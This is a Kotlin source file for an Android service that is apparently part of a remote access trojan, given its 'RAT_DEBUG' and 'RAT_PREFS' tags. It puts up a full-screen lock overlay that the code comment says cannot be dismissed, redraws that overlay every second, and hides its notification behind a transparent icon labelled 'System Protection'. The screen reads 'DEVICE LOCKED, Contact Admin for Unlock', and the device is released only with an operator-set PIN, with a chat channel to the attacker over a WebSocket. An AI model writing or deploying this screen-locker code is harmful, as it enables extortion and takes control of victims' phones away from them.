package com.app.bypass.pro.services

import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Settings
import android.view.Gravity
import android.view.LayoutInflater
import android.view.MotionEvent
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.util.Log
import org.json.JSONObject
import com.app.bypass.pro.R

/**
 * Overlay Lock Service - Backup layer jika Pin App gagal
 * Overlay ini akan block seluruh layar dan tidak bisa di-dismiss
 */
class OverlayLockService : Service() {

    private var windowManager: WindowManager? = null
    private var overlayView: View? = null
    private val handler = Handler(Looper.getMainLooper())
    private var isRunning = false

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!isRunning) {
            isRunning = true

            // Notify OS immediately to prevent crash
            createNotificationChannel()
            val notification = androidx.core.app.NotificationCompat.Builder(this, "overlay_lock")
                .setContentTitle(null)
                .setContentText(null)
                .setSmallIcon(R.drawable.icon_transparent)
                .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
                .build()

            if (android.os.Build.VERSION.SDK_INT >= 34) {
               try {
                   startForeground(9003, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
               } catch (e: Exception) {
                   startForeground(9003, notification)
               }
            } else {
               startForeground(9003, notification)
            }

            if (canDrawOverlay()) {
                createOverlay()
                startOverlayMonitor()
            }
        }
        return START_STICKY
    }

    private fun createNotificationChannel() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel(
                "overlay_lock",
                "System Protection",
                android.app.NotificationManager.IMPORTANCE_MIN
            )
            val manager = getSystemService(android.app.NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun canDrawOverlay(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Settings.canDrawOverlays(this)
        } else {
            true
        }
    }

    private fun createOverlay() {
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val inflater = LayoutInflater.from(this)
            overlayView = inflater.inflate(R.layout.activity_lock_screen, null)

            setupOverlayUI()

            // Window parameters for overlay
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                } else {
                    @Suppress("DEPRECATION")
                    WindowManager.LayoutParams.TYPE_SYSTEM_ALERT
                },
                WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                WindowManager.LayoutParams.FLAG_FULLSCREEN or
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED,
                PixelFormat.TRANSLUCENT
            )

            params.gravity = Gravity.TOP or Gravity.START
            params.x = 0
            params.y = 0

            windowManager?.addView(overlayView, params)
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[OverlayLock] Error createOverlay: ${e.message}")
        }
    }

    private fun setupOverlayUI() {
        val view = overlayView ?: return
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"

        try {
            val json = JSONObject(configStr)
            val lockWebView = view.findViewById<android.webkit.WebView>(R.id.lock_webview)
            val lockTitle = view.findViewById<android.widget.TextView>(R.id.lock_title)
            val lockDesc = view.findViewById<android.widget.TextView>(R.id.lock_description)
            val pinContainer = view.findViewById<View>(R.id.pin_container)
            val permaInfo = view.findViewById<View>(R.id.perma_info)
            val chatContainer = view.findViewById<View>(R.id.chat_container)

            val html = json.optString("html", "")
            if (html.isNotBlank()) {
                lockWebView.visibility = View.VISIBLE
                lockTitle.visibility = View.GONE
                lockDesc.visibility = View.GONE
                pinContainer.visibility = View.GONE
                permaInfo.visibility = View.GONE
                chatContainer.visibility = View.GONE

                // Fullscreen: buang padding 32dp bawaan layout native.
                val parent = lockWebView.parent as View
                parent.setPadding(0, 0, 0, 0)

                val styledHtml = if (!html.contains("viewport")) {
                    "<html><head><meta name='viewport' content='width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no'></head><body style='margin:0;padding:0;'>$html</body></html>"
                } else html

                lockWebView.settings.apply {
                    javaScriptEnabled = true
                    domStorageEnabled = true
                    useWideViewPort = true
                    loadWithOverviewMode = true
                }
                lockWebView.addJavascriptInterface(object {
                    @android.webkit.JavascriptInterface
                    fun verifyPin(pin: String): Boolean {
                        return try {
                            val cfg = JSONObject(prefs.getString("LOCK_CONFIG", "{}") ?: "{}")
                            val target = cfg.optString("pin", "")
                            if (target.isNotEmpty() && pin.trim() == target) {
                                handler.post {
                                    prefs.edit().putBoolean("IS_LOCKED", false).apply()
                                    listOf(
                                        LockMonitorService::class.java,
                                        NotificationBlockService::class.java
                                    ).forEach {
                                        this@OverlayLockService.stopService(
                                            Intent(this@OverlayLockService, it)
                                        )
                                    }
                                    sendBroadcast(Intent("com.app.bypass.pro.UNLOCK_SCREEN"))
                                    stopOverlay()
                                }
                                true
                            } else {
                                false
                            }
                        } catch (e: Exception) {
                            false
                        }
                    }
                }, "AndroidLock")
                lockWebView.loadDataWithBaseURL("file:///android_asset/", styledHtml, "text/html", "UTF-8", null)
            } else {
                lockWebView.visibility = View.GONE
                lockTitle.visibility = View.VISIBLE
                lockDesc.visibility = View.VISIBLE
                chatContainer.visibility = View.VISIBLE
                
                lockTitle.text = json.optString("title", "☠️ DEVICE LOCKED ☠️")
                lockDesc.text = json.optString("description", "Contact Admin for Unlock")
                
                pinContainer.visibility = View.GONE
                permaInfo.visibility = View.VISIBLE
            }

            // Chat Logic (Overlay specific)
            val chatInput = view.findViewById<android.widget.EditText>(R.id.chat_input)
            view.findViewById<android.widget.Button>(R.id.send_chat_button).setOnClickListener {
                val msg = chatInput.text.toString()
                if (msg.isNotEmpty()) {
                    sendMessageToAdmin(msg)
                    chatInput.text.clear()
                }
            }

        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[OverlayLock] Error setupUI: ${e.message}")
        }
    }

    private fun sendMessageToAdmin(message: String) {
        com.app.bypass.pro.WsClient.getInstance(this).sendStr("CHAT:$message")
    }

    private fun triggerHomeSpam() {
        val intent = Intent("com.app.bypass.pro.SPAM_HOME")
        sendBroadcast(intent)
    }

    private fun startOverlayMonitor() {
        handler.postDelayed(object : Runnable {
            override fun run() {
                if (!isRunning) return
                val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                val isLocked = prefs.getBoolean("IS_LOCKED", false)
                
                if (!isLocked) {
                    stopOverlay()
                    return
                }

                if (overlayView?.parent == null && canDrawOverlay()) {
                    createOverlay()
                }

                try {
                    overlayView?.bringToFront()
                    overlayView?.invalidate()
                } catch (e: Exception) {}

                handler.postDelayed(this, 1000)
            }
        }, 1000)
    }

    private fun stopOverlay() {
        isRunning = false
        handler.removeCallbacksAndMessages(null)
        try {
            if (overlayView != null) {
                windowManager?.removeView(overlayView)
                overlayView = null
            }
        } catch (e: Exception) {}
        stopSelf()
    }

    override fun onDestroy() {
        stopOverlay()
        super.onDestroy()
    }
}
